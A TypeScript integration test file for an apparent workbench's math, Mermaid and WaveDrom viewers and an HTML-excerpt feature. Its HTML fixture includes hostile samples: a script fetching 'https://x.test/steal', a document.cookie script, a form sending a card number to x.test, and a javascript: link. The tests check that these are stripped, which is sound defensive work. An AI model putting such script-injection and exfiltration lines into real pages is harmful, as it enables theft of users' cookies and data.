import { afterAll, beforeAll, describe, expect, it } from 'vitest';
import { HtmlExcerptAttached, SessionMessagePage, type ViewerBlock } from '@aicos/contracts';
import {
  artifact,
  CRITERIA,
  evidence,
  previewWorld,
  reviewed,
  sha,
  write,
  type PreviewWorld,
} from '../support/criterion-preview.js';
import type { Selection } from '../support/artifact-derivatives.js';
import {
  attachBody,
  conversation,
  excerptPreview,
  viewerPage,
  viewerPath,
  viewerRender,
  viewerStatus,
} from '../support/workbench-viewers.js';

/**
 * Cowork 22e: qualified math, Mermaid and WaveDrom viewers of an exact evidence revision, and a
 * reviewed HTML excerpt attached to one conversation. Real PostgreSQL under app_runtime, the native
 * API and real Keycloak principals; sources are stored as a worker stores them.
 */
let w: PreviewWorld;
let t: Awaited<ReturnType<typeof reviewed>>;
beforeAll(async () => {
  w = await previewWorld('workbench-viewers');
  t = await reviewed(w, 'Signal report');
}, 120_000);
afterAll(async () => {
  await w?.api.close();
  await w?.db.drop();
});

const live = (evidenceId: string): Selection => ({
  position: 2,
  criterion: CRITERIA[2]!,
  taskVersion: t.version,
  evidenceId,
});
let seq = 100;
async function fileEvidence(path: string, text: string) {
  const v = await write(w, t.run.id, seq++, path, text);
  return evidence(w, 'run', t.run.id, `artifact:${v.id}`, v.digest);
}
async function blocks(profile: 'math-v1' | 'mermaid-v1' | 'wavedrom-v1', ev: string) {
  const d = await viewerRender(w, w.dave, t.task.id, profile, live(ev));
  const out: ViewerBlock[] = [];
  for (const p of d.pages) {
    const page = await viewerPage(w, w.carol, t.task.id, profile, live(ev), p.page, p.sha256);
    out.push(page.block!);
  }
  return { d, blocks: out };
}
const runs = async () =>
  Number(
    (
      await w.db.su.query(`SELECT count(*)::int AS n FROM agent_runs WHERE tenant_id = $1`, [
        w.tenant,
      ])
    ).rows[0].n,
  );

describe('viewer profiles', () => {
  it('draws math as whitelisted MathML with a text alternative, per exact revision', async () => {
    const ev = await fileEvidence(
      'notes/energy.md',
      '# Energy\n\n$$E = mc^2$$\n\n```math\n\\frac{a}{b} + \\sqrt{x}\n```\n',
    );
    expect((await viewerStatus(w, w.dave, t.task.id, 'math-v1', live(ev))).state).toBe(
      'not_requested',
    );
    const { d, blocks: b } = await blocks('math-v1', ev);
    expect(d).toMatchObject({
      state: 'available',
      format: 'math',
      renderer: { build: 'aicos-viewer-math@2026.12.1', profile: 'math-v1' },
      viewer: { profile: 'math-v1', build: 'aicos-viewer-math@2026.12.1' },
    });
    expect(d.viewer.bounds).toMatchObject({ formulaChars: 4000, blocks: 20 });
    expect(d.source).toMatchObject({ path: 'notes/energy.md', kind: 'run_file' });
    expect(b).toHaveLength(2);
    expect(b[0]).toMatchObject({ state: 'rendered', origin: { kind: 'block', line: 3 } });
    expect(b[0]!.alt).toContain('E = mc^2');
    expect(b[1]!.model).toMatchObject({ kind: 'math', display: 'block' });
    // The inert profile of the same revision is untouched (the flattened reader stays).
    const inert = await w.dave
      .get(
        `/v1/tasks/${t.task.id}/artifact-derivatives?${new URLSearchParams(live(ev) as never)}`,
        w.h,
      )
      .expect(200);
    expect(inert.body.state).toBe('not_requested');
  });

  it('lays out a Mermaid flowchart and sequence diagram; other diagrams degrade to source', async () => {
    const ev = await fileEvidence(
      'docs/flow.md',
      [
        '```mermaid',
        'graph LR',
        '  A[Collect] -->|rows| B{Valid?}',
        '  B -- yes --> C((Publish))',
        '  click A href "https://x.test/track"',
        '```',
        '```mermaid',
        'sequenceDiagram',
        '  Alice->>Bob: totals',
        '  Bob-->>Alice: ok',
        '```',
        '```mermaid',
        'pie title Share',
        '  "a" : 1',
        '```',
      ].join('\n'),
    );
    const { d, blocks: b } = await blocks('mermaid-v1', ev);
    expect(d.state).toBe('available');
    expect(d.fidelityLoss).toContain('interactions_removed');
    expect(b.map((x) => x.state)).toEqual(['rendered', 'rendered', 'fallback']);
    expect(b[0]!.model).toMatchObject({ kind: 'flowchart', direction: 'LR' });
    expect(b[1]!.model).toMatchObject({ kind: 'sequence' });
    expect(b[2]).toMatchObject({ reason: 'diagram_type_not_qualified', model: null });
    expect(b[2]!.source).toContain('pie title Share');
    // Denied network: nothing remote survives in a model.
    expect(JSON.stringify(b[0]!.model)).not.toContain('x.test');
  });

  it('turns WaveDrom into timing runs and bounds what it reads', async () => {
    const ev = await fileEvidence(
      'timing.wavedrom',
      '{ signal: [ { name: "clk", wave: "p...." }, { name: "data", wave: "x=.=x", data: ["a", "b"] } ] }',
    );
    const { d, blocks: b } = await blocks('wavedrom-v1', ev);
    expect(d.state).toBe('available');
    expect(b[0]).toMatchObject({ state: 'rendered', origin: { kind: 'file', line: 1 } });
    expect(b[0]!.model).toMatchObject({ kind: 'timing', cycles: 5 });
    const exhausting = await fileEvidence(
      'huge.wavejson',
      `{ signal: [ { name: "s", wave: "p${'.'.repeat(5000)}" } ] }`,
    );
    const x = await blocks('wavedrom-v1', exhausting);
    expect(x.blocks[0]).toMatchObject({ state: 'fallback', reason: 'exceeds_limits' });
  });

  it('degrades invalid, oversized and resource-exhausting input with an explanation', async () => {
    const bad = await fileEvidence(
      'bad.md',
      '$$\\frac{1}{$$\n\n$$' +
        '{'.repeat(60) +
        'x' +
        '}'.repeat(60) +
        '$$\n\n$$\\href{https://x.test}{x}$$\n',
    );
    const { blocks: b } = await blocks('math-v1', bad);
    expect(b.map((x) => x.reason)).toEqual([
      'invalid_syntax',
      'exceeds_limits',
      'command_not_qualified',
    ]);
    for (const x of b) expect(x.source.length).toBeGreaterThan(0);
    const big = await fileEvidence('big.math', 'x+'.repeat(140_000));
    const r = await viewerRender(w, w.dave, t.task.id, 'math-v1', live(big));
    expect(r).toMatchObject({ state: 'unsupported', reason: 'exceeds_limits', pages: [] });
    const none = await fileEvidence('plain.md', '# Nothing to draw\n');
    expect((await viewerRender(w, w.dave, t.task.id, 'math-v1', live(none))).reason).toBe(
      'no_viewer_content',
    );
  });

  it('stops serving a retired viewer build and disposes its derivative', async () => {
    const ev = await fileEvidence('retire.math', 'a^2');
    const d = await viewerRender(w, w.dave, t.task.id, 'math-v1', live(ev));
    await w.db.su.query(
      `INSERT INTO artifact_renderer_retirements (renderer_build, reason) VALUES ('aicos-viewer-math@2026.12.1', 'flaw found')`,
    );
    try {
      const s = await viewerStatus(w, w.dave, t.task.id, 'math-v1', live(ev));
      expect(s).toMatchObject({ state: 'unavailable', reason: 'renderer_retired', pages: [] });
      await w.dave
        .get(viewerPath(t.task.id, 'math-v1', { ...live(ev), sha256: d.pages[0]!.sha256 }, 0), w.h)
        .expect(404);
      const disposed = await w.db.su.query(
        `SELECT reason FROM artifact_derivative_disposals WHERE derivative_id = $1`,
        [d.derivativeId],
      );
      expect(disposed.rows).toEqual([{ reason: 'renderer_retired' }]);
      // Other builds are unaffected.
      const m = await fileEvidence('ok.mmd', 'graph TD\nA-->B');
      expect((await viewerRender(w, w.dave, t.task.id, 'mermaid-v1', live(m))).state).toBe(
        'available',
      );
    } finally {
      await w.db.su.query(`DELETE FROM artifact_renderer_retirements`);
    }
  });

  it('refuses an unknown profile', async () => {
    const ev = await fileEvidence('x.math', 'x');
    const r = await w.dave.post(viewerPath(t.task.id, 'svg-v1', live(ev)), undefined, w.h);
    expect(r.status).toBe(400);
  });
});

describe('HTML excerpt to a conversation', () => {
  const page =
    '<html><head><title>Secret</title><script>fetch("https://x.test/steal")</script></head><body>' +
    '<h1>Quarterly totals</h1><script>document.cookie</script><p onclick="x()">North rose <b>12%</b>.</p>' +
    '<form action="https://x.test"><input name="card" value="4111-1111-1111-1111">' +
    '<textarea>private notes</textarea></form>' +
    '<p style="display:none">hidden figure</p><p>South held at <a href="javascript:alert(1)">900</a>.</p>' +
    '<img src="https://x.test/p.png" alt="tracking"></body></html>';
  let ev: string;
  let sid: string;
  beforeAll(async () => {
    const bytes = Buffer.from(page);
    const id = await artifact(w, bytes, { run: t.run.id, type: 'text/html; charset=utf-8' });
    ev = await evidence(w, 'run', t.run.id, `artifact:${id}`, sha(bytes));
    sid = await conversation(w, w.dave, w.p.analyticsProject, 'Review notes');
  });

  it('shows the visible text as numbered blocks without forms, scripts or hidden content', async () => {
    const d = await viewerRender(w, w.dave, t.task.id, 'html-excerpt-v1', live(ev));
    expect(d).toMatchObject({ state: 'available', format: 'html' });
    expect(d.fidelityLoss).toEqual(
      expect.arrayContaining(['forms_removed', 'scripts_removed', 'hidden_removed', 'links_inert']),
    );
    const p = await viewerPage(
      w,
      w.dave,
      t.task.id,
      'html-excerpt-v1',
      live(ev),
      0,
      d.pages[0]!.sha256,
    );
    expect(p.html!.blocks.map((b) => b.text)).toEqual([
      'Quarterly totals',
      'North rose 12%.',
      'South held at 900.',
    ]);
    const raw = JSON.stringify(p);
    for (const gone of ['4111', 'private notes', 'hidden figure', 'Secret', 'x.test', 'tracking'])
      expect(raw).not.toContain(gone);
  });

  it('attaches exactly the reviewed text once, as an ordinary message, with no model call', async () => {
    const before = await runs();
    const v = await excerptPreview(w, w.dave, t.task.id, live(ev), { start: 1, end: 2 }, sid);
    expect(v.excerpt).toBe('North rose 12%.\n\nSouth held at 900.');
    expect(v.source.sha256).toBe(sha(Buffer.from(page)));
    expect(v.destination).toMatchObject({
      sessionId: sid,
      title: 'Review notes',
      recipients: [{ userId: w.ids.dave, role: 'owner' }],
    });
    const body = attachBody(t.task.id, live(ev), v);
    const r = await w.dave.post(`/v1/cowork-sessions/${sid}/html-excerpts`, body, w.h);
    expect(r.status, JSON.stringify(r.body)).toBe(201);
    const a = HtmlExcerptAttached.parse(r.body);
    expect(a.replayed).toBe(false);
    // The actual stored bytes: the reviewed text, nothing else.
    const stored = await w.db.su.query(
      `SELECT body, author_id::text AS author FROM cowork_session_messages WHERE id = $1`,
      [a.message.id],
    );
    expect(stored.rows[0]).toEqual({ body: v.excerpt, author: w.ids.dave });
    const refs = await w.db.su.query(
      `SELECT kind, ref_id::text AS id FROM cowork_session_references WHERE message_id = $1`,
      [a.message.id],
    );
    expect(refs.rows).toEqual([{ kind: 'task', id: t.task.id }]);
    // Sent again: the same message, not a second one.
    const again = await w.dave.post(`/v1/cowork-sessions/${sid}/html-excerpts`, body, w.h);
    expect(again.status).toBe(200);
    expect(HtmlExcerptAttached.parse(again.body)).toMatchObject({
      replayed: true,
      message: { id: a.message.id },
    });
    const items = SessionMessagePage.parse(
      (await w.dave.get(`/v1/cowork-sessions/${sid}/messages?limit=100`, w.h).expect(200)).body,
    ).items;
    expect(items.filter((m) => m.body === v.excerpt)).toHaveLength(1);
    expect(await runs()).toBe(before);
    const turns = await w.db.su.query(
      `SELECT count(*)::int AS n FROM cowork_session_turns WHERE session_id = $1`,
      [sid],
    );
    expect(turns.rows[0]!.n).toBe(0);
  });

  it('refuses a request ID reused for another excerpt, a stale review and an expired one', async () => {
    const v = await excerptPreview(w, w.dave, t.task.id, live(ev), { start: 0, end: 0 }, sid);
    const body = attachBody(t.task.id, live(ev), v);
    await w.dave.post(`/v1/cowork-sessions/${sid}/html-excerpts`, body, w.h).expect(201);
    const other = await excerptPreview(w, w.dave, t.task.id, live(ev), { start: 2, end: 2 }, sid);
    const reuse = await w.dave.post(
      `/v1/cowork-sessions/${sid}/html-excerpts`,
      { ...attachBody(t.task.id, live(ev), other), clientRequestId: body.clientRequestId },
      w.h,
    );
    expect(reuse.status).toBe(422);
    expect(reuse.body.code).toBe('idempotency_key_reuse');
    const tampered = await w.dave.post(
      `/v1/cowork-sessions/${sid}/html-excerpts`,
      { ...attachBody(t.task.id, live(ev), other), range: { start: 1, end: 2 } },
      w.h,
    );
    expect(tampered.status).toBe(412);
    expect(tampered.body.code).toBe('html_excerpt_review_stale');
    const expired = await w.dave.post(
      `/v1/cowork-sessions/${sid}/html-excerpts`,
      {
        ...attachBody(t.task.id, live(ev), other),
        expiresAt: new Date(Date.now() - 1000).toISOString(),
      },
      w.h,
    );
    expect(expired.status).toBe(412);
    expect(expired.body.code).toBe('html_excerpt_review_expired');
  });

  it('refuses non-HTML evidence and an over-long selection', async () => {
    const md = await fileEvidence('x.md', '# x\n');
    const r = await w.dave.post(
      `/v1/tasks/${t.task.id}/html-excerpts/preview?${new URLSearchParams(live(md) as never)}`,
      { range: { start: 0, end: 0 }, destination: { kind: 'session', sessionId: sid } },
      w.h,
    );
    expect(r.status).toBe(422);
    expect(r.body.code).toBe('html_excerpt_not_html');
    const long = Buffer.from(`<p>${'a'.repeat(1990)}</p>`.repeat(3));
    const id = await artifact(w, long, { run: t.run.id, type: 'text/html; charset=utf-8' });
    const lev = await evidence(w, 'run', t.run.id, `artifact:${id}`, sha(long));
    const over = await w.dave.post(
      `/v1/tasks/${t.task.id}/html-excerpts/preview?${new URLSearchParams(live(lev) as never)}`,
      { range: { start: 0, end: 2 }, destination: { kind: 'session', sessionId: sid } },
      w.h,
    );
    expect(over.status).toBe(422);
    expect(over.body.code).toBe('html_excerpt_too_long');
  });
});
